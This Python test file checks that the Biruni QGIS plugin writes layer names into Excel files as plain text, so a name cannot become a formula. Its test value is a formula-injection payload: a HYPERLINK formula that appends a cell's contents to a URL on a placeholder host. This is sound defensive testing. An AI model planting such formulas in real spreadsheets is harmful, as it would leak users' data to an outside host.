"""Names that come from a layer stay text in the Excel files Biruni writes: "=..." never becomes a formula.

run: engine\\bin\\python-qgis.bat tests\\test_excel_text_only.py
"""
import os
import sys
import tempfile

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
sys.path.insert(0, os.path.join(ROOT, "app", "plugins"))
from qgis.core import QgsApplication  # noqa: E402

app = QgsApplication([], False)
app.initQgis()
import openpyxl  # noqa: E402
from biruni.algorithms import deed_parcel, delivery_check, parcel_description, quantities  # noqa: E402

ok = True
EVIL = '=HYPERLINK("http://x.invalid/?"&A1,"open")'


def check(name, cond, info=""):
    global ok
    ok = ok and bool(cond)
    print("PASS" if cond else "FAIL", name, info)


path = os.path.join(tempfile.mkdtemp(prefix="biruni_xl_"), "boq.xlsx")
rows = [{"layer": EVIL, "item": EVIL, "unit": "m", "rate": 2.0, "description": EVIL, "quantity": 3.0}]
details = [{"layer": EVIL, "fid": 1, "item": EVIL, "groups": [EVIL], "date": None, "quantity": 3.0, "unit": "m"}]
quantities.write_boq(path, rows, details, ["Zone"])
cells = [c for ws in openpyxl.load_workbook(path) for line in ws.iter_rows() for c in line if c.value is not None]
bad = [c.coordinate for c in cells if c.data_type == "f" and "HYPERLINK" in str(c.value)]
check("a layer's text is never a formula in a bill of quantities", not bad, bad)
check("the text itself is kept", any(c.value == EVIL for c in cells))
check("the totals are still formulas", any(c.data_type == "f" and "SUM" in str(c.value) for c in cells))
for mod in (deed_parcel, delivery_check, parcel_description):
    with open(mod.__file__, encoding="utf-8") as f:
        text = f.read()
    check(f"{mod.__name__.split('.')[-1]} writes its rows as text", "ws.append(r)" not in text and "ws.append(list(r))" not in text)
print("ALL PASS" if ok else "SOME FAILED")
sys.stdout.flush()
os._exit(0 if ok else 1)
